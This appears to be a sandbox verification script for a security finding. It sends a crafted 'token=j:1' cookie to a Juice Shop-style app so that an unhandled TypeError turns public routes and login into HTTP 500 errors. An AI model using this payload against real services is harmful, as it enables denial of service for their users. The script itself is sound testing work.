#!/bin/sh
# G37 — global middleware updateAuthenticatedUsers does not contain its own
# failure: a non-string `token` cookie (cookie-parser "j:" JSON cookie) makes
# utils.unquote() throw a TypeError before next() is reached, turning every
# routed request (even the public GET /api/Products) into a 500.
set -u

BASE="${SANDBOX_BASE_URL:-}"
if [ -z "$BASE" ]; then
  echo "SANDBOX_BASE_URL not set" >&2
  exit 2
fi

# Baseline: public route without cookie must answer 200
base_code=$(curl -s -o /dev/null -w '%{http_code}' --max-time 30 "$BASE/api/Products")
if [ "$base_code" != "200" ]; then
  echo "baseline GET /api/Products returned $base_code (expected 200)" >&2
  exit 2
fi
echo "baseline: GET $BASE/api/Products (no cookie) -> HTTP $base_code"

# Attack: same public route with cookie token=j:1 (cookie-parser parses it to the number 1)
body=$(curl -s --max-time 30 -w '\nHTTP_CODE:%{http_code}' -H 'Cookie: token=j:1' "$BASE/api/Products")
code=$(printf '%s' "$body" | sed -n 's/^HTTP_CODE://p')
resp=$(printf '%s' "$body" | sed '/^HTTP_CODE:/d' | head -c 300)
echo "attack:   GET $BASE/api/Products  Cookie: token=j:1 -> HTTP $code"
echo "response: $resp"

# Extra evidence (non-decisive): login with valid persona also breaks under the same cookie
if [ -n "${PERSONA_CUSTOMER_A_LOGIN:-}" ] && [ -n "${PERSONA_CUSTOMER_A_PASSWORD:-}" ]; then
  payload=$(jq -n --arg e "$PERSONA_CUSTOMER_A_LOGIN" --arg p "$PERSONA_CUSTOMER_A_PASSWORD" '{email:$e,password:$p}')
  lcode=$(curl -s -o /dev/null -w '%{http_code}' --max-time 30 -H 'Content-Type: application/json' \
    -H 'Cookie: token=j:1' -d "$payload" "$BASE/rest/user/login")
  echo "extra:    POST $BASE/rest/user/login (valid customer_a creds)  Cookie: token=j:1 -> HTTP $lcode"
fi

if [ "$code" = "500" ]; then
  echo "VULNERABLE: unhandled TypeError in updateAuthenticatedUsers turns a public 200 into 500"
  exit 0
fi
if [ -n "$code" ]; then
  echo "defense held: malformed cookie ignored (HTTP $code)"
  exit 3
fi
echo "no response from app" >&2
exit 2
